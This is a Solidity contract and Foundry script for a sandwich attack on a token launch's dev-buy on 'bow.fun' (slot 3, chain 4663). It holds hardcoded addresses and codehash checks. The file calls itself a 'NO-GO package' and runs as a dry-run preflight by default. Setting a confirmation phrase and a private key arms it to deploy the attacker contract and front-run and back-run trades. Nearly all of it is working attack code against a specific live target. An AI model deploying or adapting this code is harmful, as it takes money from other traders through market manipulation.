// SPDX-License-Identifier: MIT
pragma solidity 0.8.26;

interface Vm354 {
    function envOr(string calldata name, string calldata defaultValue) external returns (string memory);
    function envOr(string calldata name, uint256 defaultValue) external returns (uint256);
    function envOr(string calldata name, address defaultValue) external returns (address);
    function addr(uint256 privateKey) external returns (address);
    function load(address target, bytes32 slot) external view returns (bytes32);
    function startBroadcast(uint256 privateKey) external;
    function stopBroadcast() external;
}
interface IERC20354 { function balanceOf(address) external view returns (uint256); function transfer(address,uint256) external returns(bool); }
interface IPM354 {
    struct SwapParams { bool zeroForOne; int256 amountSpecified; uint160 sqrtPriceLimitX96; }
    struct PoolKey { address currency0; address currency1; uint24 fee; int24 tickSpacing; address hooks; }
    function unlock(bytes calldata data) external returns (bytes memory);
    function swap(PoolKey memory key, SwapParams memory params, bytes calldata hookData) external returns (int256);
    function take(address currency, address to, uint256 amount) external;
    function settle() external payable returns (uint256);
    function sync(address currency) external;
}
interface IHub354 {
    function getSlotInfo(uint8 slot) external view returns (uint8, bool, bool, address, address, address, address, address, uint256);
    function getSlotConfig(uint8 slot) external view returns (address poolManager, address positionManager, address permit2, uint16 receiverBps, uint24 poolFee, int24 tickSpacing, address whitelister, bool isWhitelistEnabled);
    function launchCount() external view returns (uint256);
}

/// @notice Attacker contract for the bow.fun slot-3 launch dev-buy sandwich (EX-354, NO-GO package).
contract SandwichAttacker {
    IPM354 constant PM = IPM354(0x8366a39CC670B4001A1121B8F6A443A643e40951);
    address constant NVDA = 0xd0601CE157Db5bdC3162BbaC2a2C8aF5320D9EEC;
    address constant NATIVE = address(0);
    address public immutable owner;

    constructor() { owner = msg.sender; }
    receive() external payable {}
    modifier onlyOwner() { require(msg.sender == owner, "owner"); _; }

    function buy() external payable onlyOwner {
        require(msg.value > 0, "zero value");
        PM.unlock(abi.encode(uint8(0), msg.value));
    }

    function sellAll() external onlyOwner {
        uint256 bal = IERC20354(NVDA).balanceOf(address(this));
        if (bal > 0) PM.unlock(abi.encode(uint8(1), bal));
        uint256 ethBal = address(this).balance;
        if (ethBal > 0) payable(owner).transfer(ethBal);
    }

    function unlockCallback(bytes calldata data) external returns (bytes memory) {
        require(msg.sender == address(PM), "pm");
        (uint8 act, uint256 amt) = abi.decode(data, (uint8, uint256));
        IPM354.PoolKey memory key = IPM354.PoolKey({currency0: NATIVE, currency1: NVDA, fee: 10000, tickSpacing: 200, hooks: address(0)});
        if (act == 0) {
            int256 d = PM.swap(key, IPM354.SwapParams({zeroForOne: true, amountSpecified: -int256(amt), sqrtPriceLimitX96: 4295128740}), "");
            int128 d0 = int128(d >> 128); int128 d1 = int128(d);
            require(d0 < 0, "d0 sign");
            PM.settle{value: uint256(uint128(-d0))}();
            if (d1 > 0) PM.take(NVDA, address(this), uint256(uint128(d1)));
        } else {
            int256 d = PM.swap(key, IPM354.SwapParams({zeroForOne: false, amountSpecified: -int256(amt), sqrtPriceLimitX96: 1461446703485210103287273052203988822378723970341}), "");
            int128 d0 = int128(d >> 128); int128 d1 = int128(d);
            if (d0 > 0) PM.take(NATIVE, address(this), uint256(uint128(d0)));
            if (d1 < 0) { PM.sync(NVDA); IERC20354(NVDA).transfer(address(PM), uint256(uint128(-d1))); PM.settle(); }
        }
        return "";
    }
}

/// @notice Guarded Foundry script. Default mode (no CONFIRM_BROADCAST / no PRIVATE_KEY) is pure preflight.
contract SandwichScript {
    Vm354 private constant vm = Vm354(address(uint160(uint256(keccak256("hevm cheat code")))));
    address private constant LOG = 0x000000000000000000636F6e736F6c652e6c6f67;

    uint256 private constant CHAINID = 4663;
    address private constant HUB = 0x229Faa919ABf14279E2461Dba53F039c5B4C7E29;
    address private constant HUB_IMPL = 0xda788f3CFcD27d145F4b16372f6B655F835FeCCb;
    address private constant HELPER = 0x3f3E64A488F9642768Cb82e05120F4484cebBFa7;
    address private constant PM = 0x8366a39CC670B4001A1121B8F6A443A643e40951;
    address private constant NVDA = 0xd0601CE157Db5bdC3162BbaC2a2C8aF5320D9EEC;
    bytes32 private constant HUB_HASH = 0x79bdc1e6dfce3cff7a8921bea02037d28e7c1de7a4cda345d1b8c59448e2ccbf;
    bytes32 private constant HUB_IMPL_HASH = 0x1d9def1fd142aeb1d408a439cea32ebca239439f4b58b1dab34f5093af15b982;
    bytes32 private constant HELPER_HASH = 0xa2a4cecdef87e26b13b5e5c3a7c2521f2203adfdd0140c3fe12d781e09a814b0;
    bytes32 private constant PM_HASH = 0xbd3881180b547f5fe817545743cfb4343e96b1bc6640dcd70c106b0066e95626;
    bytes32 private constant NVDA_HASH = 0x6c1fdd40002dcb440c7fff6a84171404d279ccb057803b65826f7546acd65630;
    bytes32 private constant IMPL_SLOT = 0x360894a13ba1a3210667c828492db98dca3e2076cc3735a920a3ca505d382bbc;
    bytes32 private constant CONFIRM_HASH = keccak256("YES_I_UNDERSTAND_EX354_BROADCAST");

    event log_named_uint(string key, uint256 val);
    event log_named_address(string key, address val);

    receive() external payable {}

    function run() external {
        require(block.chainid == CHAINID, "ABORT: wrong chain id (want 4663)");
        require(HUB.code.length == 130 && HUB.codehash == HUB_HASH, "ABORT: Hub proxy code changed");
        require(HUB_IMPL.code.length == 21643 && HUB_IMPL.codehash == HUB_IMPL_HASH, "ABORT: Hub impl code changed");
        require(vm.load(HUB, IMPL_SLOT) == bytes32(uint256(uint160(HUB_IMPL))), "ABORT: Hub impl slot changed");
        require(HELPER.code.length == 8129 && HELPER.codehash == HELPER_HASH, "ABORT: helper code changed");
        require(PM.code.length == 24009 && PM.codehash == PM_HASH, "ABORT: PoolManager code changed");
        require(NVDA.codehash == NVDA_HASH, "ABORT: NVDA token code changed");

        (uint8 version, bool active, bool launchEnabled, address npm, address weth, address router, address locker, address treasury, uint256 launchFee) = IHub354(HUB).getSlotInfo(3);
        npm; weth; router; locker; treasury; launchFee;
        (address poolManager, , , uint16 receiverBps, uint24 poolFee, int24 tickSpacing, address whitelister, bool whitelisted) = IHub354(HUB).getSlotConfig(3);
        require(active && launchEnabled, "ABORT: slot 3 disabled");
        require(poolManager == PM, "ABORT: slot3 PM mismatch");
        require(!whitelisted, "ABORT: slot3 now whitelisted");
        uint256 lc = IHub354(HUB).launchCount();
        emit log_named_uint("hub_launchCount", lc);
        emit log_named_uint("slot3_version", version);
        emit log_named_uint("slot3_poolFee", poolFee);
        emit log_named_uint("slot3_tickSpacing", uint256(int256(tickSpacing)));
        emit log_named_address("slot3_whitelister", whitelister);
        emit log_named_uint("slot3_receiverBps", receiverBps);
        emit log_named_uint("helper_eth_wei", HELPER.balance);

        string memory confirm = vm.envOr("CONFIRM_BROADCAST", string(""));
        uint256 pk = vm.envOr("PRIVATE_KEY", uint256(0));
        bool armed = (keccak256(bytes(confirm)) == CONFIRM_HASH && pk != 0);
        if (!armed) {
            emit log_named_uint("dry_run", 1);
            emit log_named_uint("warn_no_live_victim_and_private_mempool", 1);
            return;
        }
        address sender = vm.addr(pk);
        emit log_named_address("broadcast_sender", sender);
        string memory action = vm.envOr("ACTION", string("preflight"));
        bytes32 ah = keccak256(bytes(action));
        if (ah == keccak256("deploy")) {
            vm.startBroadcast(pk);
            SandwichAttacker attacker = new SandwichAttacker();
            vm.stopBroadcast();
            emit log_named_address("deployed_attacker", address(attacker));
        } else if (ah == keccak256("buy")) {
            address attacker = vm.envOr("ATTACKER", address(0));
            require(attacker != address(0), "ABORT: ATTACKER env required");
            uint256 front = vm.envOr("FRONT_WEI", uint256(0.05 ether));
            vm.startBroadcast(pk);
            SandwichAttacker(payable(attacker)).buy{value: front}();
            vm.stopBroadcast();
            emit log_named_uint("bought_front_wei", front);
        } else if (ah == keccak256("sell")) {
            address attacker = vm.envOr("ATTACKER", address(0));
            require(attacker != address(0), "ABORT: ATTACKER env required");
            vm.startBroadcast(pk);
            SandwichAttacker(payable(attacker)).sellAll();
            vm.stopBroadcast();
            emit log_named_uint("sold_all", 1);
        } else {
            revert("ABORT: ACTION must be deploy|buy|sell; NO-GO package default preflight");
        }
    }
}
